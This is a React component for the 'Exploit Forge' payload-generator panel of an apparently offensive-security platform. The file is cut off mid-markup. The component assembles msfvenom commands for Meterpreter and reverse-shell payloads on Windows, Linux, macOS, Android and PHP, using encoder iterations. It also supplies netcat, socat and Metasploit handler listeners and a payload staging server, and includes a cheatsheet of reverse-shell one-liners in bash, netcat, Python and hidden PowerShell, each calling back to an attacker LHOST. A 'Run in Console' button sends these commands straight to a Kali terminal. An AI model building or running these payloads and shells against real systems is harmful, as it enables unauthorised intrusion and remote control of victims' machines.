import React, { useState, useEffect, useCallback } from 'react';
import { useTenantStorage } from '../hooks/useTenantStorage';
import {
  generateReverseShell,
  generateWebShell,
  getPayloadStatus,
  listPayloadEncoders,
  listPayloadTypes,
  runMsfvenom,
} from '../services/api';
import { getApiErrorMessage, notifyFeedback } from '../utils/apiError';
import {
  Target,
  Sword,
  Zap,
  Shield,
  Cpu,
  Activity,
  Download,
  Terminal as TermIcon,
  FileCode,
  CheckCircle2,
  Copy,
  History,
  Clipboard,
  Radio,
  Headphones,
  Play,
  RefreshCw,
  AlertTriangle,
  Check,
  Layers,
  Sparkles,
  Code,
  Flame
} from 'lucide-react';

const PAYLOAD_TEMPLATES = [
  { label: 'Windows x64 Meterpreter (EXE)', val: 'windows/x64/meterpreter/reverse_tcp', format: 'exe', arch: 'x64' },
  { label: 'Windows x86 Meterpreter (EXE)', val: 'windows/meterpreter/reverse_tcp', format: 'exe', arch: 'x86' },
  { label: 'Linux x64 Shell (ELF)', val: 'linux/x64/shell_reverse_tcp', format: 'elf', arch: 'x64' },
  { label: 'Linux x86 Shell (ELF)', val: 'linux/x86/shell_reverse_tcp', format: 'elf', arch: 'x86' },
  { label: 'Python Reverse Shell (PY)', val: 'python/meterpreter/reverse_tcp', format: 'py', arch: 'python' },
  { label: 'PHP Web Shell (PHP)', val: 'php/meterpreter/reverse_tcp', format: 'php', arch: 'php' },
  { label: 'Android APK Meterpreter', val: 'android/meterpreter/reverse_tcp', format: 'apk', arch: 'android' },
  { label: 'macOS x64 Shell (Mach-O)', val: 'osx/x64/shell_reverse_tcp', format: 'macho', arch: 'x64' },
  { label: 'WAR Java Shell (WAR)', val: 'java/jsp_shell_reverse_tcp', format: 'war', arch: 'java' },
  { label: 'PowerShell Script (PS1)', val: 'windows/x64/meterpreter/reverse_tcp', format: 'ps1', arch: 'windows' },
];

const SCRIPT_TEMPLATES = [
  {
    label: 'Python Socket Port Scanner',
    ext: 'py',
    desc: 'Lightweight threaded TCP port scanner testing open ports',
    code: `#!/usr/bin/env python3
import socket
import sys

target = "127.0.0.1"
ports = [21, 22, 23, 25, 53, 80, 110, 139, 443, 445, 1433, 3306, 3389, 8080]

print(f"[*] Scanning {target}...")
for port in ports:
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(0.5)
    res = sock.connect_ex((target, port))
    if res == 0:
        print(f"[+] Port {port:5d}/tcp is OPEN")
    sock.close()
print("[*] Scan complete.")`
  },
  {
    label: 'Bash Host Ping Sweeper',
    ext: 'sh',
    desc: 'Fast Layer-3 ICMP discovery scan across local /24 subnet',
    code: `#!/bin/bash
SUBNET="192.168.1"
echo "[*] Scanning subnet \${SUBNET}.0/24..."
for i in $(seq 1 254); do
  (ping -c 1 -W 1 \${SUBNET}.\$i > /dev/null 2>&1 && echo "[+] Host up: \${SUBNET}.\$i") &
done
wait
echo "[*] Ping sweep complete."`
  },
  {
    label: 'Linux Privilege Escalation Triage',
    ext: 'sh',
    desc: 'Audits sudo permissions, SUID binaries, capabilities, and crontabs',
    code: `#!/bin/bash
echo "=== SYSTEM IDENTITY ==="
id && uname -a
echo ""
echo "=== SUDO PRIVILEGES ==="
sudo -l 2>/dev/null
echo ""
echo "=== SUID BINARIES ==="
find / -perm -4000 -type f -exec ls -la {} + 2>/dev/null
echo ""
echo "=== FILE CAPABILITIES ==="
getcap -r / 2>/dev/null
echo ""
echo "=== CRONTAB ENTRIES ==="
cat /etc/crontab /etc/cron.*/* 2>/dev/null | grep -v '^#'`
  },
  {
    label: 'Windows System & Patch Auditor',
    ext: 'bat',
    desc: 'Audits Windows architecture, missing KBs, users, and open ports',
    code: `@echo off
echo [*] System Architecture and OS:
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type"
echo.
echo [*] Installed Hotfixes / Patches:
wmic qfe get HotFixID,InstalledOn /format:table
echo.
echo [*] Local Users & Administrators:
net user
net localgroup administrators
echo.
echo [*] Active Network Connections:
netstat -ano | findstr /i "listening established"`
  },
  {
    label: 'Python HTTP Security Headers Inspector',
    ext: 'py',
    desc: 'Checks web server response headers for security hardening flags',
    code: `#!/usr/bin/env python3
import urllib.request
import sys

target = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8005"
print(f"[*] Inspecting headers for {target}...")

req = urllib.request.Request(target, headers={"User-Agent": "AegisCore-Auditor/1.0"})
try:
    with urllib.request.urlopen(req, timeout=5) as response:
        headers = dict(response.info())
        security_headers = [
            "Strict-Transport-Security", "Content-Security-Policy",
            "X-Frame-Options", "X-Content-Type-Options", "Referrer-Policy"
        ]
        for sh in security_headers:
            val = headers.get(sh, "MISSING")
            flag = "[+]" if val != "MISSING" else "[-]"
            print(f"{flag} {sh}: {val}")
except Exception as e:
    print(f"[!] Request failed: {e}")`
  },
  {
    label: 'Reverse Shell Syntaxes Cheatsheet',
    ext: 'txt',
    desc: 'Standard multi-platform reverse connection syntax reference for labs',
    code: `# === Multi-Platform Reverse Connection Reference (Educational / CTF Labs) ===

# 1. BASH
bash -i >& /dev/tcp/<LHOST>/<LPORT> 0>&1

# 2. NETCAT (Traditional)
nc -e /bin/bash <LHOST> <LPORT>

# 3. NETCAT (OpenBSD FIFO)
rm /tmp/f; mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc <LHOST> <LPORT> >/tmp/f

# 4. PYTHON 3
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<LHOST>",<LPORT>));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'

# 5. POWERSHELL
powershell -NoP -NonI -W Hidden -Exec Bypass -Command New-Object System.Net.Sockets.TCPClient("<LHOST>",<LPORT>);...`
  }
];

const IP_REGEX = /^(\d{1,3}\.){3}\d{1,3}$|^[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}$/;
const PORT_REGEX = /^\d{1,5}$/;

export default function PayloadGen({
  call,
  backendOnline,
  onAsk
}: {
  call?: any;
  backendOnline?: boolean;
  onAsk?: (prompt: string) => void;
}) {
  const [mode, setMode] = useState<'msf' | 'listener' | 'script' | 'server'>('msf');
  const [serverTypes, setServerTypes] = useState<string[]>(['python', 'bash', 'nc', 'powershell']);
  const [serverEncoders, setServerEncoders] = useState<string[]>(['base64', 'url', 'hex']);
  const [shellLang, setShellLang] = useState('python');
  const [webShellLang, setWebShellLang] = useState('php');
  const [form, setForm] = useState({
    payload_type: 'linux/x64/shell_reverse_tcp',
    lhost: '192.168.1.5',
    lport: '4444',
    format: 'elf',
    bad_chars: '',
    encoder: 'x64/shikata_ga_nai',
    iterations: '3'
  });
  const [busy, setBusy] = useState(false);
  const [output, setOutput] = useState('');
  const [status, setStatus] = useState<{ installed?: boolean; status?: string; msfvenom_path?: string } | null>(null);
  const [checkingStatus, setCheckingStatus] = useState(false);
  const slicePayloadHistory = useCallback((items: any[]) => items.slice(-20), []);
  const [history, setHistory, clearHistory] = useTenantStorage<any[]>('cyberai_payload_history', [], {
    transformBeforeSave: slicePayloadHistory,
  });
  const [validationErrors, setValidationErrors] = useState<{ lhost?: string; lport?: string }>({});

  const showToast = (message: string, type: 'info' | 'success' | 'warning' | 'error' = 'success') => {
    notifyFeedback(type, message, 'Exploit Forge');
  };

  const fetchStatus = async () => {
    setCheckingStatus(true);
    try {
      const res = await getPayloadStatus(call);
      if (res) {
        setStatus(res);
      }
    } catch (e) {
      console.error('Failed to fetch payload status', e);
    } finally {
      setCheckingStatus(false);
    }
  };

  useEffect(() => {
    fetchStatus();
    Promise.allSettled([listPayloadTypes(), listPayloadEncoders()]).then(([tRes, eRes]) => {
      if (tRes.status === 'fulfilled' && Array.isArray(tRes.value?.types)) setServerTypes(tRes.value.types);
      if (eRes.status === 'fulfilled' && Array.isArray(eRes.value?.encoders)) setServerEncoders(eRes.value.encoders);
    });
  }, []);

  useEffect(() => {
    const handler = (e: any) => {
      const { title, id, platform } = e.detail || {};
      const archMatch = (title || platform || '').toLowerCase();
      const matchedTemplate = PAYLOAD_TEMPLATES.find(t =>
        archMatch.includes(t.arch) || (t.format && archMatch.includes(t.format))
      );

      setForm(prev => ({
        ...prev,
        payload_type: matchedTemplate ? matchedTemplate.val : prev.payload_type,
        format: matchedTemplate ? matchedTemplate.format : prev.format,
      }));

      setMode('msf');
      setOutput(
        `[!] TACTICAL TARGET DISPATCHED\n[*] TARGET ADVISORY: ${id || 'N/A'}\n[*] TARGET TITLE: ${title || 'Generic'}\n[*] DETECTED PLATFORM: ${platform || 'unknown'}\n\n[>] Configured payload: ${matchedTemplate ? matchedTemplate.val : form.payload_type}\n[>] Adjust LHOST / LPORT parameters below and click FORGE PAYLOAD.`
      );
      showToast(`Tactical context loaded for ${id || 'target'}`, 'success');
    };
    window.addEventListener('cyberai:forge', handler);
    return () => window.removeEventListener('cyberai:forge', handler);
  }, [form.payload_type]);

  const validate = () => {
    const errors: { lhost?: string; lport?: string } = {};
    if (form.lhost && !IP_REGEX.test(form.lhost.trim())) {
      errors.lhost = 'Enter a valid IP (e.g. 192.168.1.5) or hostname';
    }
    const portNum = parseInt(form.lport, 10);
    if (!PORT_REGEX.test(form.lport) || isNaN(portNum) || portNum < 1 || portNum > 65535) {
      errors.lport = 'Port must be between 1 and 65535';
    }
    setValidationErrors(errors);
    return Object.keys(errors).length === 0;
  };

  const getComputedCommand = () => {
    let cmd = `msfvenom -p ${form.payload_type} LHOST=${form.lhost} LPORT=${form.lport} -f ${form.format}`;
    if (form.bad_chars.trim()) {
      cmd += ` -b "${form.bad_chars.trim()}"`;
    }
    return cmd;
  };

  const generate = async () => {
    if (!validate()) {
      showToast('Please correct validation errors', 'warning');
      return;
    }
    setBusy(true);
    const cliCmd = getComputedCommand();
    setOutput(
      `[~] INITIALIZING FORGE SEQUENCE\n[*] PAYLOAD: ${form.payload_type}\n[*] LHOST: ${form.lhost} | LPORT: ${form.lport}\n[*] FORMAT: ${form.format.toUpperCase()}\n[*] COMMAND SYNTAX:\n    ${cliCmd}\n\n[PROCESSING EXECUTION GATE...]`
    );

    try {
      const res = await runMsfvenom(form, call);
      if (res) {
        const out = `[+] FORGE SYNTAX & SPECIFICATION READY\n\nCOMMAND USED:\n${res.command || cliCmd}\n\nSTATUS / ENGINE LOGS:\n${res.output || 'Payload syntax verified and recorded in mission history.'}`;
        setOutput(out);
        setHistory(prev => [
          {
            payload: form.payload_type,
            format: form.format,
            lhost: form.lhost,
            lport: form.lport,
            timestamp: new Date().toISOString(),
            command: res.command || cliCmd
          },
          ...prev
        ].slice(0, 20));
        showToast('Payload specification forged successfully', 'success');
      }
    } catch (e: any) {
      setOutput(
        `[*] CLI COMMAND SYNTAX GENERATED:\n    ${cliCmd}\n\n[!] Note: Local msfvenom execution bridge returned an error: ${e?.message || 'Host environment offline'}.\n[*] The generated command syntax above can be launched directly in Kali Console.`
      );
      showToast('Generated command syntax (dry-run mode)', 'info');
    } finally {
      setBusy(false);
    }
  };

  const copyToClipboard = (textToCopy?: string) => {
    const text = textToCopy || output;
    if (!text) return;
    navigator.clipboard.writeText(text);
    showToast('Copied to clipboard', 'success');
  };

  const runInTerminal = (customCmd?: string) => {
    let cmdToRun = customCmd;
    if (!cmdToRun) {
      const cmdMatch = output.match(/COMMAND USED:\n(.+)/);
      cmdToRun = cmdMatch ? cmdMatch[1] : getComputedCommand();
    }
    if (cmdToRun) {
      window.dispatchEvent(new CustomEvent('cyberai:nav', { detail: { tab: 'terminal' } }));
      setTimeout(() => {
        window.dispatchEvent(new CustomEvent('cyberai:exec', { detail: cmdToRun }));
      }, 150);
      showToast(`Dispatched to Kali Console: ${cmdToRun}`);
    }
  };

  const pasteFromClipboard = async () => {
    try {
      const text = await navigator.clipboard.readText();
      const ipMatch = text.match(/\b(?:\d{1,3}\.){3}\d{1,3}\b/);
      const portMatch = text.match(/\b(\d{4,5})\b/);
      if (ipMatch) {
        setForm(prev => ({ ...prev, lhost: ipMatch[0] }));
        showToast(`Pasted LHOST: ${ipMatch[0]}`);
      }
      if (portMatch) {
        setForm(prev => ({ ...prev, lport: portMatch[0] }));
        showToast(`Pasted LPORT: ${portMatch[0]}`);
      }
    } catch {
      showToast('Unable to read from clipboard', 'error');
    }
  };

  const downloadOutput = () => {
    if (!output) return;
    const blob = new Blob([output], { type: 'text/plain;charset=utf-8' });
    const url = URL.createObjectURL(blob);
    const link = document.createElement('a');
    link.href = url;
    link.download = `aegiscore-payload-${Date.now()}.txt`;
    document.body.appendChild(link);
    link.click();
    document.body.removeChild(link);
    URL.revokeObjectURL(url);
    showToast('Output saved as file', 'success');
  };

  return (
    <div className="space-y-6 animate-in fade-in duration-500 relative">
      {/* HUD Header */}
      <div className="flex flex-col sm:flex-row justify-between items-start sm:items-center gap-4">
        <div>
          <h2 className="text-3xl font-black text-white mb-1 uppercase tracking-tight italic flex items-center gap-3">
            Exploit Forge & Generator
            <span className="text-xs px-2.5 py-0.5 rounded-full font-mono font-normal not-italic bg-alert-red/10 border border-alert-red/30 text-alert-red">
              Arsenal v4.2
            </span>
          </h2>
          <p className="text-xs text-text-dim flex items-center gap-2">
            <Zap className="w-3.5 h-3.5 text-nexus-blue" />
            Payload Syntax Synthesis, Catch Listeners & Tactical Scripts
          </p>
        </div>

        {/* Forge Status Badge */}
        <div className="flex items-center gap-2">
          <div className="flex items-center gap-2 px-3 py-1.5 bg-panel/40 border border-slate-800 rounded-xl text-xs">
            <span
              className={`w-2 h-2 rounded-full ${
                status?.installed ? 'bg-cyber-lime shadow-[0_0_8px_rgba(50,255,126,0.6)] animate-pulse' : 'bg-yellow-400'
              }`}
            />
            <span className="font-mono text-[11px] text-slate-300">
              {status?.installed ? 'MSFVenom: Active' : 'Syntax & Forge Mode'}
            </span>
            <button
              onClick={fetchStatus}
              disabled={checkingStatus}
              title="Refresh MSF Status"
              className="p-1 hover:text-white text-slate-500 rounded transition-colors"
            >
              <RefreshCw className={`w-3 h-3 ${checkingStatus ? 'animate-spin' : ''}`} />
            </button>
          </div>
        </div>
      </div>

      {/* Mode Navigation Tabs */}
      <div className="flex items-center gap-2 border-b border-slate-800/80 pb-3">
        <button
          onClick={() => setMode('msf')}
          className={`px-4 py-2 rounded-xl text-xs font-black uppercase tracking-wider flex items-center gap-2 transition-all ${
            mode === 'msf'
              ? 'bg-alert-red text-black shadow-lg shadow-alert-red/20'
              : 'bg-panel/40 text-slate-400 hover:text-white border border-slate-800'
          }`}
        >
          <Target className="w-3.5 h-3.5" />
          <span>Payload Forge</span>
        </button>

        <button
          onClick={() => setMode('listener')}
          className={`px-4 py-2 rounded-xl text-xs font-black uppercase tracking-wider flex items-center gap-2 transition-all ${
            mode === 'listener'
              ? 'bg-cyber-lime text-black shadow-lg shadow-cyber-lime/20'
              : 'bg-panel/40 text-slate-400 hover:text-white border border-slate-800'
          }`}
        >
          <Headphones className="w-3.5 h-3.5" />
          <span>Catch Listeners</span>
        </button>

        <button
          onClick={() => setMode('script')}
          className={`px-4 py-2 rounded-xl text-xs font-black uppercase tracking-wider flex items-center gap-2 transition-all ${
            mode === 'script'
              ? 'bg-nexus-blue text-white shadow-lg shadow-nexus-blue/20'
              : 'bg-panel/40 text-slate-400 hover:text-white border border-slate-800'
          }`}
        >
          <Code className="w-3.5 h-3.5" />
          <span>Script Forge</span>
        </button>

        <button
          onClick={() => setMode('server')}
          className={`px-4 py-2 rounded-xl text-xs font-black uppercase tracking-wider flex items-center gap-2 transition-all ${
            mode === 'server'
              ? 'bg-purple-500 text-white shadow-lg shadow-purple-500/20'
              : 'bg-panel/40 text-slate-400 hover:text-white border border-slate-800'
          }`}
        >
          <Flame className="w-3.5 h-3.5" />
          <span>Shells API</span>
        </button>
      </div>

      <div className="grid grid-cols-1 xl:grid-cols-12 gap-6">
        {/* Left Control Column */}
        <div className="xl:col-span-5 space-y-6">
          {mode === 'msf' && (
            <div className="bg-panel/30 backdrop-blur-md border border-slate-800/60 p-6 rounded-2xl shadow-xl space-y-5 animate-in zoom-in-95 duration-200">
              <h4 className="text-[11px] font-black text-white uppercase tracking-widest flex items-center gap-2 pb-2 border-b border-slate-800">
                <FileCode className="w-4 h-4 text-nexus-blue" />
                Payload Syntax Generator
              </h4>

              <div className="space-y-4">
                <div>
                  <label className="text-[10px] font-bold text-slate-400 uppercase tracking-widest block mb-1.5">
                    Target Architecture & Template
                  </label>
                  <select
                    className="w-full bg-ink/70 border border-slate-800 text-white p-3 rounded-xl focus:border-nexus-blue outline-none transition-all font-mono text-xs cursor-pointer"
                    value={form.payload_type}
                    onChange={e => {
                      const template = PAYLOAD_TEMPLATES.find(t => t.val === e.target.value);
                      setForm({
                        ...form,
                        payload_type: e.target.value,
                        format: template ? template.format : form.format
                      });
                    }}
                  >
                    {PAYLOAD_TEMPLATES.map(t => (
                      <option key={`${t.val}-${t.format}`} value={t.val}>
                        {t.label}
                      </option>
                    ))}
                  </select>
                </div>

                <div className="grid grid-cols-2 gap-3">
                  <div>
                    <label className="text-[10px] font-bold text-slate-400 uppercase tracking-widest block mb-1.5">
                      LHOST (Listening IP)
                    </label>
                    <div className="relative">
                      <input
                        type="text"
                        className={`w-full bg-ink/70 border ${
                          validationErrors.lhost ? 'border-alert-red' : 'border-slate-800'
                        } text-white p-3 pr-8 rounded-xl focus:border-nexus-blue outline-none transition-all font-mono text-xs`}
                        value={form.lhost}
                        onChange={e => {
                          setForm({ ...form, lhost: e.target.value });
                          setValidationErrors(prev => ({ ...prev, lhost: '' }));
                        }}
                      />
                      <button
                        onClick={pasteFromClipboard}
                        className="absolute right-2.5 top-3 p-1 text-slate-500 hover:text-nexus-blue transition-colors"
                        title="Paste IP from clipboard"
                      >
                        <Clipboard className="w-3.5 h-3.5" />
                      </button>
                    </div>
                    {validationErrors.lhost && (
                      <span className="text-[9px] text-alert-red mt-1 block font-medium">
                        {validationErrors.lhost}
                      </span>
                    )}
                  </div>

                  <div>
                    <label className="text-[10px] font-bold text-slate-400 uppercase tracking-widest block mb-1.5">
                      LPORT (Listening Port)
                    </label>
                    <input
                      type="text"
                      className={`w-full bg-ink/70 border ${
                        validationErrors.lport ? 'border-alert-red' : 'border-slate-800'
                      } text-white p-3 rounded-xl focus:border-nexus-blue outline-none transition-all font-mono text-xs`}
                      value={form.lport}
                      onChange={e => {
                        setForm({ ...form, lport: e.target.value });
                        setValidationErrors(prev => ({ ...prev, lport: '' }));
                      }}
                    />
                    {validationErrors.lport && (
                      <span className="text-[9px] text-alert-red mt-1 block font-medium">
                        {validationErrors.lport}
                      </span>
                    )}
                  </div>
                </div>

                <div className="grid grid-cols-2 gap-3">
                  <div>
                    <label className="text-[10px] font-bold text-slate-400 uppercase tracking-widest block mb-1.5">
                      Output Format (-f)
                    </label>
                    <select
                      className="w-full bg-ink/70 border border-slate-800 text-white p-3 rounded-xl focus:border-nexus-blue outline-none transition-all font-mono text-xs cursor-pointer"
                      value={form.format}
                      onChange={e => setForm({ ...form, format: e.target.value })}
                    >
                      <option value="elf">ELF (Linux Executable)</option>
                      <option value="exe">EXE (Windows Executable)</option>
                      <option value="raw">Raw Shellcode</option>
                      <option value="py">Python Script</option>
                      <option value="php">PHP Script</option>
                      <option value="ps1">PowerShell (.ps1)</option>
                      <option value="macho">Mach-O (macOS)</option>
                      <option value="war">WAR (Tomcat / Java)</option>
                      <option value="apk">Android APK</option>
                    </select>
                  </div>

                  <div>
                    <label className="text-[10px] font-bold text-slate-400 uppercase tracking-widest block mb-1.5">
                      Bad Chars Filter (-b)
                    </label>
                    <input
                      type="text"
                      placeholder='e.g. \x00\x0a\x0d'
                      className="w-full bg-ink/70 border border-slate-800 text-white p-3 rounded-xl focus:border-nexus-blue outline-none transition-all font-mono text-xs"
                      value={form.bad_chars}
                      onChange={e => setForm({ ...form, bad_chars: e.target.value })}
                    />
                  </div>
                </div>

                {/* Live CLI Syntax Preview */}
                <div className="pt-2">
                  <label className="text-[10px] font-bold text-slate-500 uppercase tracking-wider block mb-1">
                    Live CLI Command Preview:
                  </label>
                  <div className="p-3 bg-black/60 border border-slate-800 rounded-xl font-mono text-xs text-cyber-lime break-all flex items-center justify-between gap-2">
                    <span>{getComputedCommand()}</span>
                    <button
                      onClick={() => copyToClipboard(getComputedCommand())}
                      className="p-1 hover:text-white text-slate-500 shrink-0"
                      title="Copy command preview"
                    >
                      <Copy className="w-3.5 h-3.5" />
                    </button>
                  </div>
                </div>

                <div className="flex gap-2 pt-2">
                  <button
                    onClick={generate}
                    disabled={busy}
                    className="flex-1 py-3.5 bg-alert-red hover:bg-red-600 text-black font-black rounded-xl text-xs uppercase tracking-widest transition-all active:scale-95 disabled:opacity-50 flex items-center justify-center gap-2 shadow-lg shadow-alert-red/20"
                  >
                    {busy ? <Cpu className="w-4 h-4 animate-spin" /> : <Flame className="w-4 h-4" />}
                    <span>{busy ? 'Forging...' : 'Forge Payload'}</span>
                  </button>

                  <button
                    onClick={() => runInTerminal(getComputedCommand())}
                    className="px-4 py-3.5 bg-nexus-blue/20 hover:bg-nexus-blue/30 text-nexus-blue border border-nexus-blue/40 font-bold rounded-xl text-xs uppercase tracking-wider transition-all flex items-center gap-1.5"
                    title="Launch directly in Kali Console"
                  >
                    <TermIcon className="w-3.5 h-3.5" />
                    <span>Run in Console</span>
                  </button>
                </div>
              </div>
            </div>
          )}

          {mode === 'listener' && (
            <div className="bg-panel/30 backdrop-blur-md border border-slate-800/60 p-6 rounded-2xl shadow-xl space-y-4 animate-in zoom-in-95 duration-200">
              <h4 className="text-[11px] font-black text-white uppercase tracking-widest flex items-center gap-2 pb-2 border-b border-slate-800">
                <Headphones className="w-4 h-4 text-cyber-lime" />
                Catch Listeners
              </h4>
              <p className="text-xs text-slate-400">
                Pre-configured listener syntaxes for port <strong className="text-white">{form.lport}</strong>:
              </p>

              <div className="space-y-3">
                {/* Netcat Listener */}
                <div className="p-4 bg-ink/60 border border-slate-800 rounded-xl space-y-2">
                  <div className="flex justify-between items-center">
                    <span className="text-xs font-bold text-white uppercase tracking-wider">Netcat Listener</span>
                    <span className="text-[10px] font-mono text-slate-500">nc -lvnp</span>
                  </div>
                  <div className="p-2 bg-black/50 border border-slate-800/80 rounded-lg font-mono text-xs text-cyber-lime">
                    nc -lvnp {form.lport}
                  </div>
                  <div className="flex gap-2 pt-1">
                    <button
                      onClick={() => copyToClipboard(`nc -lvnp ${form.lport}`)}
                      className="flex-1 py-1.5 bg-deep/50 hover:bg-deep border border-slate-800 rounded-lg text-[10px] font-bold uppercase text-slate-300 hover:text-white transition-all flex items-center justify-center gap-1"
                    >
                      <Copy className="w-3 h-3" /> Copy
                    </button>
                    <button
                      onClick={() => runInTerminal(`nc -lvnp ${form.lport}`)}
                      className="flex-1 py-1.5 bg-cyber-lime/10 hover:bg-cyber-lime/20 text-cyber-lime border border-cyber-lime/30 rounded-lg text-[10px] font-bold uppercase transition-all flex items-center justify-center gap-1"
                    >
                      <Play className="w-3 h-3" /> Run in Console
                    </button>
                  </div>
                </div>

                {/* Socat TTY Listener */}
                <div className="p-4 bg-ink/60 border border-slate-800 rounded-xl space-y-2">
                  <div className="flex justify-between items-center">
                    <span className="text-xs font-bold text-white uppercase tracking-wider">Socat Full TTY</span>
                    <span className="text-[10px] font-mono text-slate-500">socat</span>
                  </div>
                  <div className="p-2 bg-black/50 border border-slate-800/80 rounded-lg font-mono text-xs text-cyber-lime break-all">
                    socat file:`tty`,raw,echo=0 tcp-listen:{form.lport}
                  </div>
                  <div className="flex gap-2 pt-1">
                    <button
                      onClick={() => copyToClipboard(`socat file:\`tty\`,raw,echo=0 tcp-listen:${form.lport}`)}
                      className="flex-1 py-1.5 bg-deep/50 hover:bg-deep border border-slate-800 rounded-lg text-[10px] font-bold uppercase text-slate-300 hover:text-white transition-all flex items-center justify-center gap-1"
                    >
                      <Copy className="w-3 h-3" /> Copy
                    </button>
                    <button
                      onClick={() => runInTerminal(`socat file:\`tty\`,raw,echo=0 tcp-listen:${form.lport}`)}
                      className="flex-1 py-1.5 bg-cyber-lime/10 hover:bg-cyber-lime/20 text-cyber-lime border border-cyber-lime/30 rounded-lg text-[10px] font-bold uppercase transition-all flex items-center justify-center gap-1"
                    >
                      <Play className="w-3 h-3" /> Run in Console
                    </button>
                  </div>
                </div>

                {/* Metasploit Multi-Handler */}
                <div className="p-4 bg-ink/60 border border-slate-800 rounded-xl space-y-2">
                  <div className="flex justify-between items-center">
                    <span className="text-xs font-bold text-white uppercase tracking-wider">Metasploit Multi-Handler</span>
                    <span className="text-[10px] font-mono text-slate-500">msfconsole</span>
                  </div>
                  <div className="p-2 bg-black/50 border border-slate-800/80 rounded-lg font-mono text-xs text-nexus-blue break-all">
                    msfconsole -q -x "use exploit/multi/handler; set PAYLOAD {form.payload_type}; set LHOST {form.lhost}; set LPORT {form.lport}; run"
                  </div>
                  <div className="flex gap-2 pt-1">
                    <button
                      onClick={() =>
                        copyToClipboard(
                          `msfconsole -q -x "use exploit/multi/handler; set PAYLOAD ${form.payload_type}; set LHOST ${form.lhost}; set LPORT ${form.lport}; run"`
                        )
                      }
                      className="flex-1 py-1.5 bg-deep/50 hover:bg-deep border border-slate-800 rounded-lg text-[10px] font-bold uppercase text-slate-300 hover:text-white transition-all flex items-center justify-center gap-1"
                    >
                      <Copy className="w-3 h-3" /> Copy
                    </button>
                    <button
                      onClick={() =>
                        runInTerminal(
                          `msfconsole -q -x "use exploit/multi/handler; set PAYLOAD ${form.payload_type}; set LHOST ${form.lhost}; set LPORT ${form.lport}; run"`
                        )
                      }
                      className="flex-1 py-1.5 bg-nexus-blue/20 hover:bg-nexus-blue/30 text-nexus-blue border border-nexus-blue/30 rounded-lg text-[10px] font-bold uppercase transition-all flex items-center justify-center gap-1"
                    >
                      <Play className="w-3 h-3" /> Run in Console
                    </button>
                  </div>
                </div>

                {/* Staging Web Server */}
                <div className="p-4 bg-ink/60 border border-slate-800 rounded-xl space-y-2">
                  <div className="flex justify-between items-center">
                    <span className="text-xs font-bold text-white uppercase tracking-wider">Python Payload Server</span>
                    <span className="text-[10px] font-mono text-slate-500">http.server</span>
                  </div>
                  <div className="p-2 bg-black/50 border border-slate-800/80 rounded-lg font-mono text-xs text-cyber-lime">
                    python3 -m http.server 8000
                  </div>
                  <div className="flex gap-2 pt-1">
                    <button
                      onClick={() => copyToClipboard('python3 -m http.server 8000')}
                      className="flex-1 py-1.5 bg-deep/50 hover:bg-deep border border-slate-800 rounded-lg text-[10px] font-bold uppercase text-slate-300 hover:text-white transition-all flex items-center justify-center gap-1"
                    >
                      <Copy className="w-3 h-3" /> Copy
                    </button>
                    <button
                      onClick={() => runInTerminal('python3 -m http.server 8000')}
                      className="flex-1 py-1.5 bg-cyber-lime/10 hover:bg-cyber-lime/20 text-cyber-lime border border-cyber-lime/30 rounded-lg text-[10px] font-bold uppercase transition-all flex items-center justify-center gap-1"
                    >
                      <Play className="w-3 h-3" /> Run in Console
                    </button>
                  </div>
                </div>
              </div>
            </div>
          )}

          {mode === 'script' && (
            <div className="bg-panel/30 backdrop-blur-md border border-slate-800/60 p-6 rounded-2xl shadow-xl space-y-4 animate-in zoom-in-95 duration-200">
              <h4 className="text-[11px] font-black text-white uppercase tracking-widest flex items-center gap-2 pb-2 border-b border-slate-800">
                <Code className="w-4 h-4 text-nexus-blue" />
                Tactical Automation Scripts
              </h4>
              <p className="text-xs text-slate-400">
                Pick a template to load into the output viewport for inspection or deployment:
              </p>

              <div className="space-y-2.5 max-h-[360px] overflow-y-auto custom-scrollbar pr-1">
                {SCRIPT_TEMPLATES.map((t, i) => (
                  <button
                    key={i}
                    onClick={() => {
                      setOutput(`[+] SCRIPT LOADED: ${t.label} (.${t.ext})\n[*] DESCRIPTION: ${t.desc}\n\n${t.code}`);
                      showToast(`Loaded ${t.label}`, 'success');
                    }}
                    className="w-full p-3.5 bg-ink/60 border border-slate-800 hover:border-nexus-blue/50 rounded-xl text-left transition-all group"
                  >
                    <div className="flex justify-between items-center mb-1">
                      <span className="text-xs font-black text-white uppercase tracking-wide group-hover:text-nexus-blue transition-colors">
                        {t.label}
                      </span>
                      <span className="text-[10px] font-mono px-2 py-0.5 rounded bg-deep text-slate-400 uppercase">
                        .{t.ext}
                      </span>
                    </div>
                    <div className="text-[10px] text-slate-500 leading-tight">{t.desc}</div>
                  </button>
                ))}
              </div>
            </div>
          )}

          {mode === 'server' && (
            <div className="bg-panel/30 backdrop-blur-md border border-slate-800/60 p-6 rounded-2xl shadow-xl space-y-4 animate-in zoom-in-95 duration-200">
              <h4 className="text-[11px] font-black text-white uppercase tracking-widest flex items-center gap-2 pb-2 border-b border-slate-800">
                <Flame className="w-4 h-4 text-purple-400" />
                Server Payload API Synthesis
              </h4>
              <div className="grid grid-cols-2 gap-3">
                <div>
                  <label className="text-[10px] font-bold text-slate-400 uppercase block mb-1">Reverse Shell Lang</label>
                  <select
                    value={shellLang}
                    onChange={(e) => setShellLang(e.target.value)}
                    className="w-full bg-ink/70 border border-slate-800 text-white p-2.5 rounded-xl font-mono text-xs"
                  >
                    {serverTypes.map((t: any) => {
                      const val = typeof t === 'string' ? t : t?.name || String(t);
                      return <option key={val} value={val}>{val}</option>;
                    })}
                  </select>
                </div>
                <div>
                  <label className="text-[10px] font-bold text-slate-400 uppercase block mb-1">Web Shell Lang</label>
                  <select
                    value={webShellLang}
                    onChange={(e) => setWebShellLang(e.target.value)}
                    className="w-full bg-ink/70 border border-slate-800 text-white p-2.5 rounded-xl font-mono text-xs"
                  >
                    {['php', 'jsp', 'aspx', 'python'].map((w) => (
                      <option key={w} value={w}>{w}</option>
                    ))}
                  </select>
                </div>
              </div>
              <div className="text-[10px] font-mono text-slate-400">
